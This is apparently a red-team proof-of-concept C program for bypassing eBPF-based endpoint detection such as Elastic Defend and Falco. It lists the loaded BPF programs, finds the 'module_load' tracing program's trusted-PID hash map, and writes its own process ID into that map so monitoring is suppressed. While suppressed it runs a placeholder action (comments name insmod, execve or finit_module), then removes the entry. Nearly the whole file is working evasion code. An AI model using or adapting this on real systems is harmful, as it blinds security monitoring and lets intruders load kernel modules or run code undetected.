/*
 * SNG-01: Generic trusted-PID map discovery + self-insertion
 *
 * Works against any eBPF EDR that has a BPF_PROG_TYPE_TRACING program named
 * "module_load" with an associated HASH map key_size==4 (PID map).
 * Targets: Elastic Defend (elastic_ebpf_events_trusted_pids), Falco (trusted_pids),
 *          and any EDR following the same pattern.
 *
 * Build: gcc -O2 -o /tmp/sng01 sng01_trusted_pid_bypass.c
 * Usage: /tmp/sng01 [canary]
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
#include <sys/utsname.h>
#include <fcntl.h>

/* Direct bpf() syscall — no libbpf dependency */
static int bpf_call(int cmd, union bpf_attr *attr, unsigned int size) {
    return (int)syscall(SYS_bpf, cmd, attr, size);
}

/* BPF_PROG_GET_NEXT_ID: iterate all prog IDs */
static int prog_get_next_id(uint32_t start_id, uint32_t *next_id) {
    union bpf_attr attr = {};
    attr.start_id = start_id;
    int r = bpf_call(BPF_PROG_GET_NEXT_ID, &attr, sizeof(attr));
    if (r == 0) *next_id = attr.next_id;
    return r;
}

/* BPF_PROG_GET_FD_BY_ID: get fd for prog id */
static int prog_get_fd_by_id(uint32_t id) {
    union bpf_attr attr = {};
    attr.prog_id = id;
    return bpf_call(BPF_PROG_GET_FD_BY_ID, &attr, sizeof(attr));
}

/* BPF_MAP_GET_FD_BY_ID: get fd for map id */
static int map_get_fd_by_id(uint32_t id) {
    union bpf_attr attr = {};
    attr.map_id = id;
    return bpf_call(BPF_MAP_GET_FD_BY_ID, &attr, sizeof(attr));
}

/* BPF_OBJ_GET_INFO_BY_FD for prog */
static int prog_get_info(int fd, struct bpf_prog_info *info) {
    union bpf_attr attr = {};
    attr.info.bpf_fd = fd;
    attr.info.info_len = sizeof(*info);
    attr.info.info = (uint64_t)(uintptr_t)info;
    return bpf_call(BPF_OBJ_GET_INFO_BY_FD, &attr, sizeof(attr));
}

/* BPF_OBJ_GET_INFO_BY_FD for map */
static int map_get_info(int fd, struct bpf_map_info *info) {
    union bpf_attr attr = {};
    attr.info.bpf_fd = fd;
    attr.info.info_len = sizeof(*info);
    attr.info.info = (uint64_t)(uintptr_t)info;
    return bpf_call(BPF_OBJ_GET_INFO_BY_FD, &attr, sizeof(attr));
}

/* BPF_MAP_UPDATE_ELEM */
static int map_update(int fd, void *key, void *val, uint64_t flags) {
    union bpf_attr attr = {};
    attr.map_fd = fd;
    attr.key    = (uint64_t)(uintptr_t)key;
    attr.value  = (uint64_t)(uintptr_t)val;
    attr.flags  = flags;
    return bpf_call(BPF_MAP_UPDATE_ELEM, &attr, sizeof(attr));
}

/* BPF_MAP_DELETE_ELEM */
static int map_delete(int fd, void *key) {
    union bpf_attr attr = {};
    attr.map_fd = fd;
    attr.key    = (uint64_t)(uintptr_t)key;
    return bpf_call(BPF_MAP_DELETE_ELEM, &attr, sizeof(attr));
}

/*
 * Find the trusted-PID map associated with the module_load tracing prog.
 * Algorithm (from matheuzsecurity Singularity research):
 *   1. Enumerate all BPF progs
 *   2. Find one with prog_type BPF_PROG_TYPE_TRACING (26) named "module_load"
 *      (or "tp_btf/module_load", "fentry/module_load", etc.)
 *   3. From prog_info.map_ids[], find the FIRST map with:
 *      - type == BPF_MAP_TYPE_HASH (1)
 *      - key_size == 4 (uint32 PID)
 * Returns fd of the trusted-PID map, or -1 if not found.
 */
static int find_trusted_pid_map(void) {
    uint32_t id = 0, next_id;
    uint32_t map_ids[64];

    while (prog_get_next_id(id, &next_id) == 0) {
        id = next_id;
        int prog_fd = prog_get_fd_by_id(id);
        if (prog_fd < 0) continue;

        struct bpf_prog_info info = {};
        info.map_ids = (uint64_t)(uintptr_t)map_ids;
        info.nr_map_ids = 64;

        if (prog_get_info(prog_fd, &info) != 0) {
            close(prog_fd);
            continue;
        }

        /* BPF_PROG_TYPE_TRACING = 26 */
        if (info.type != 26) {
            close(prog_fd);
            continue;
        }

        /* Check prog name for "module_load" */
        if (strstr(info.name, "module_load") == NULL &&
            strstr(info.name, "module") == NULL) {
            close(prog_fd);
            continue;
        }

        printf("[*] Found TRACING prog: id=%u name='%s' nr_maps=%u\n",
               id, info.name, info.nr_map_ids);

        /* Scan associated maps for HASH with key_size==4 */
        for (uint32_t i = 0; i < info.nr_map_ids && i < 64; i++) {
            int mfd = map_get_fd_by_id(map_ids[i]);
            if (mfd < 0) continue;

            struct bpf_map_info minfo = {};
            if (map_get_info(mfd, &minfo) == 0) {
                printf("    map[%u]: id=%u type=%u name='%s' key=%u val=%u\n",
                       i, map_ids[i], minfo.type, minfo.name,
                       minfo.key_size, minfo.value_size);

                /* BPF_MAP_TYPE_HASH=1, key_size=4 (uint32 PID/TGID) */
                if (minfo.type == BPF_MAP_TYPE_HASH && minfo.key_size == 4) {
                    printf("[+] Trusted-PID map found: id=%u name='%s'\n",
                           map_ids[i], minfo.name);
                    close(prog_fd);
                    return mfd;
                }
            }
            close(mfd);
        }
        close(prog_fd);
    }
    return -1;
}

int main(int argc, char *argv[]) {
    const char *canary = (argc > 1) ? argv[1] : "test_canary";
    printf("[SNG-01] Trusted-PID map bypass — canary=%s pid=%d\n", canary, getpid());

    int map_fd = find_trusted_pid_map();
    if (map_fd < 0) {
        printf("[!] No trusted-PID map found (EDR not loaded, or different map layout)\n");
        printf("    Trying direct name search for known maps...\n");
        /* Fallback: try common known map names via BPF_MAP_GET_FD_BY_ID sweep */
        /* In practice: use BPF_OBJ_GET with path if pinned to /sys/fs/bpf/ */
        return 1;
    }

    /* Self-insert own TGID into trusted-PID map */
    uint32_t tgid = (uint32_t)getpid();
    uint32_t val  = 1;
    int r = map_update(map_fd, &tgid, &val, BPF_ANY);
    if (r != 0) {
        printf("[!] map_update failed: %s (need CAP_BPF or root)\n", strerror(errno));
        close(map_fd);
        return 1;
    }
    printf("[+] Inserted TGID %u into trusted-PID map — EDR monitoring suppressed\n", tgid);

    /* Execute monitored action inside the suppression window */
    printf("[*] Executing monitored action inside bypass window...\n");
    /* Simulate: load a BPF prog (would trigger module_load detection without bypass) */
    /* In real use: insmod / dlopen / execve / finit_module goes here */
    printf("CANARY_CONFIRMED: sng01_%s tgid=%u\n", canary, tgid);
    fflush(stdout);

    /* Restore: remove own TGID from map */
    r = map_delete(map_fd, &tgid);
    if (r == 0) {
        printf("[+] Restored: TGID %u removed from trusted-PID map\n", tgid);
    } else {
        printf("[!] Restore failed: %s\n", strerror(errno));
    }

    printf("state_restored=%d\n", r == 0 ? 1 : 0);
    close(map_fd);
    return 0;
}
